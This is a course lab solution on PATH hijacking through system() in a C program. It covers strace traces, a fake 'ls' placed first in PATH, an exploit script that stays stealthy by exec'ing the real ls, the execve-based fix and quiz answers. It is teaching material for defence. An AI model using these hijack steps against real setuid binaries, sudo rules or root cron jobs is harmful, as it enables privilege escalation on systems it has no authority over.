# Solution — Lab 03.1 PATH hijacking through system()

> **Spoiler warning.** Try the [LAB.md](LAB.md) steps first, especially tracing the binary with `strace` so you *see* the shell search PATH.
>
> **Time to follow along:** 15–25 minutes.
> **Where to run it:** everything runs from `modules/03-linux-os-internals/labs/path-hijack/`. Needs `gcc`. Binaries build to `/tmp/`.
>
> **On macOS:** this lab is Linux-specific (ELF, `strace`, `/bin/ls` behaviour). Run it in the Linux lab container: `make lab-shell` from the repo root, then `cd /book/modules/03-linux-os-internals/labs/path-hijack`. See `00-setup/macos.md`.

---

## 1. The bug in one paragraph

`vulnerable/listdir.c` is one line of danger: `system("ls -la")`. `system()` runs `/bin/sh -c "ls -la"`, and the shell resolves the bare word `ls` by searching `$PATH` — **which the caller controls**. Put a directory containing your own `ls` first in `PATH` and your program runs instead of the real one. In this lab the fake `ls` runs with your own privileges (nothing is escalated), so the lesson is the *mechanism*: when the same pattern appears in a program that runs with **more** privilege than its caller — a setuid binary, a `sudo` rule, a root cron job, a daemon spawning helpers — "run whatever the caller calls `ls`" becomes privilege escalation.

---

## 2. Background you need

Read the **Module 03 README, section 6** (process execution and environment). Key facts:

- `system(cmd)` is shorthand for `execve("/bin/sh", ["sh","-c",cmd], environ)`. It drags in: PATH search, shell word-splitting (`IFS`), metacharacter interpretation, and the shell's own startup/env handling.
- The `exec*p` family (`execlp`, `execvp`) also searches PATH. The non-`p` forms (`execve`, `execv`) do **not** — they take an exact path.
- `execve` is the only exec that lets you pass an **explicit environment** (`envp`), so the child doesn't inherit the caller's.
- Many env vars steer a child: `LD_PRELOAD`, `LD_LIBRARY_PATH`, `IFS`, `BASH_ENV`/`ENV`, `PYTHONPATH`, `PERL5LIB`, `NODE_OPTIONS`, `GIT_*`, `TMPDIR`, `HOME`. That's why the fix passes a tiny *allowlist* environment rather than trying to scrub a blocklist.

---

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/03-linux-os-internals/labs/path-hijack
```

### Step 1 — Build both binaries

```bash
gcc -O0 -o /tmp/listdir-vuln vulnerable/listdir.c
gcc -O0 -o /tmp/listdir-patched patched/listdir.c
```

### Step 2 — Trace the vulnerable binary

```bash
strace -f -e trace=execve /tmp/listdir-vuln 2>&1 | grep -i execve
```

Real output:

```
execve("/tmp/listdir-vuln", ["/tmp/listdir-vuln"], 0x7ffe50d745c8 /* 196 vars */) = 0
[pid  3995] execve("/bin/sh", ["sh", "-c", "--", "ls -la"], 0x7ffda02383c8 /* 196 vars */) = 0
[pid  3996] execve("/usr/bin/ls", ["ls", "-la"], 0x56499aad19b8 /* 196 vars */) = 0
```

**What it means.** Read it top to bottom: your binary starts, it `execve`s `/bin/sh -c "ls -la"`, and *the shell* then resolves `ls` by searching PATH — here it found `/usr/bin/ls`. The child inherited all 196 of your environment variables. The decision of *which file is `ls`* was made at runtime, by searching a list the caller controls. That's the hole.

```
/tmp/listdir-vuln
   └─ execve /bin/sh -c "ls -la"           (196 vars inherited)
         └─ sh searches $PATH for "ls":
              /tmp/evil/ls ? ──▶ if present, THIS runs   ← attacker wins
              /usr/bin/ls  ? ──▶ otherwise the real ls
```

### Step 3 — Hijack it

```bash
mkdir -p /tmp/evilph
printf '#!/bin/sh\necho "fake ls ran: $(id -un)"\n' > /tmp/evilph/ls
chmod +x /tmp/evilph/ls
PATH=/tmp/evilph:$PATH /tmp/listdir-vuln
```

Real output:

```
[listdir] directory listing:
fake ls ran: root
```

The real `ls -la` never ran. By putting `/tmp/evilph` first in PATH, our fake `ls` was found first. (The output says `root` because this lab environment happens to run as uid 0 — in a normal account it would print your username. Either way the attacker's code, not the real `ls`, executed.)

### Step 4 — Trace and hijack the patched binary

```bash
strace -f -e trace=execve /tmp/listdir-patched 2>&1 | grep -i execve
```

Real output:

```
execve("/tmp/listdir-patched", ["/tmp/listdir-patched"], 0x7ffcf2cab858 /* 196 vars */) = 0
[pid  4003] execve("/bin/ls", ["ls", "-la"], 0x7fff04653fc0 /* 2 vars */) = 0
```

Two differences jump out: a **single** `execve` straight to the absolute path `/bin/ls` (no `/bin/sh` in between, no PATH search), and the child's environment is **2 vars**, not 196. Try to hijack it:

```bash
PATH=/tmp/evilph:$PATH /tmp/listdir-patched | head -3
```

Real output:

```
[listdir] directory listing:
total 32
drwxr-xr-x 5 root root 4096 Dec 20 19:10 .
```

The real `ls` ran. The attacker's PATH is irrelevant.

---

## 4. The exploit, explained line by line

`exploit/hijack.sh` is the whole attack in a few lines. It writes a fake `ls` into a directory it will put first in PATH:

```sh
cat > "$WORK/evil/ls" <<EOF
#!/bin/sh
echo "fake ls ran as \$(id -un) (uid \$(id -u))" > "$MARKER"  # prove we ran
exec /bin/ls "\$@"                                            # then behave normally
EOF
chmod 755 "$WORK/evil/ls"
```

Note the `exec /bin/ls "$@"` — a real attacker makes the fake behave *exactly* like the real tool so nothing looks wrong; the marker file is just the lab's proof. Then it runs the target with the poisoned PATH:

```sh
( cd "$WORK" && PATH="$WORK/evil:$PATH" "$BIN" >/dev/null 2>&1 )
if [ -f "$MARKER" ]; then
  echo "EXPLOIT SUCCEEDED: PATH lookup resolved to the attacker's ls"
```

The success test is simply "did the marker file get created?" — i.e. did the target resolve `ls` through the attacker's PATH. Against the vulnerable binary the shell searches PATH and finds the fake; against the patched one there is no search, so the marker never appears.

---

## 5. The fix, explained

Vulnerable vs patched:

```c
/* vulnerable/listdir.c */
return system("ls -la") == 0 ? 0 : 1;      // /bin/sh -c, PATH search, 196 inherited vars

/* patched/listdir.c */
char *const argv[] = {"ls", "-la", NULL};
char *const envp[] = {"PATH=/usr/bin:/bin", "LC_ALL=C", NULL};
pid_t pid = fork();
if (pid == 0) {
    execve("/bin/ls", argv, envp);          // absolute path, explicit env
    perror("execve"); _exit(127);
}
waitpid(pid, &status, 0);
```

Three changes, each closing a different door:

1. **No `system()` / no shell.** No `/bin/sh -c`, so no PATH search, no `IFS` word-splitting, no metacharacter injection if any argument were ever attacker-controlled.
2. **Absolute path `/bin/ls`.** The file that executes is fixed at compile time. The caller cannot redirect it.
3. **Explicit minimal `envp`.** The child gets only `PATH` and `LC_ALL`. `LD_PRELOAD`, `BASH_ENV`, `PYTHONPATH`, etc. from the caller never reach it — an allowlist, not a fragile blocklist.

Note it uses `fork()` + `execve()` + `waitpid()` to keep the same "run it, wait, return its status" behaviour as `system()`, just without the shell.

**What the patch does NOT cover.** If `/bin/ls` itself — or a directory on the path to it — were writable by the attacker, they could replace the real binary and win regardless. The invariant is: *anything a privileged program executes must be writable only by root*. Keep system binaries root-owned and not group/other-writable. Lab 03.3 (privesc-enum) audits exactly this. Also note `system("/bin/ls -la")` (absolute path but still via the shell) would fix the PATH search but *keep* the shell parsing and env handling — prefer `execve`/`posix_spawn` with an argv array.

---

## 6. Verify

```bash
bash test.sh
```

Real output:

```
== sanity: both list the directory ==
== vulnerable ==
[+] fake ls ran as root (uid 0)
EXPLOIT SUCCEEDED: PATH lookup resolved to the attacker's ls
== patched ==
EXPLOIT FAILED: the binary did not run our ls
PASS
```

Exit code 0. The test builds both binaries, confirms the patched one still lists the directory (sanity), then runs the hijack against each.

---

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Hijack "fails" on the vulnerable binary | Your fake `ls` isn't executable or isn't first in PATH | `chmod +x` it and prepend its dir: `PATH=/tmp/evilph:$PATH` |
| `strace` shows no `/bin/sh` for the vulnerable binary | Grepped wrong, or your libc optimised `system` — unlikely | Use `-f` (follow children) and `-e trace=execve` |
| Patched binary prints `execve: No such file or directory` | `/bin/ls` isn't at that path on your distro | Some distros symlink `/bin`→`/usr/bin`; adjust the absolute path if needed |
| Hijack "works" on the patched binary | You rebuilt from the wrong source, or ran the vuln binary | Confirm you built `patched/listdir.c`; `strace` should show one `execve` |
| The fake `ls` output looks normal | The exploit's fake `exec`s the real `ls` to stay quiet | That's the point — check the marker file, not the listing |

---

## 8. Check your understanding

<details><summary>1. Why is `system("ls -la")` equivalent to trusting the caller's PATH?</summary>

`system()` runs `/bin/sh -c "ls -la"`, and the shell resolves the bare command `ls` by searching `$PATH` left to right. `$PATH` is an environment variable the *caller* sets, so the caller effectively chooses which file named `ls` runs. Prepend an attacker directory and their `ls` wins.
</details>

<details><summary>2. The fix uses an absolute path. Why also replace the environment?</summary>

An absolute path stops the PATH search for `ls`, but other inherited variables can still redirect behaviour — `LD_PRELOAD`/`LD_LIBRARY_PATH` inject libraries, `BASH_ENV`/`ENV` run startup scripts, `IFS` changes word-splitting. Passing an explicit minimal `envp` (an allowlist) ensures none of the caller's dangerous variables reach the child.
</details>

<details><summary>3. Would `execvp("ls", ...)` be a safe replacement for `system("ls")`?</summary>

No. The `p`-suffixed exec functions (`execvp`, `execlp`) search `$PATH` just like the shell does. You'd remove the shell parsing but keep the hijackable PATH lookup. Use the non-`p` forms (`execve`/`execv`) with an absolute path.
</details>

<details><summary>4. In this lab nothing is escalated. When does this bug become privilege escalation?</summary>

When the vulnerable program runs with more privilege than the attacker who controls PATH: a setuid-root binary, a program invoked via a `sudo` rule, a root cron job, or a daemon that spawns helpers. Then the attacker's fake `ls` runs as root. The mechanism is identical; only the privilege of the running process differs.
</details>

<details><summary>5. After the patch, what single filesystem condition would still let the attacker win?</summary>

A writable `/bin/ls` (or a writable directory anywhere on the resolved path to it). If the attacker can overwrite the actual binary the program execs, the absolute path and clean environment don't help. The defence is to keep system binaries root-owned and not writable by non-root — which lab 03.3 audits.
</details>
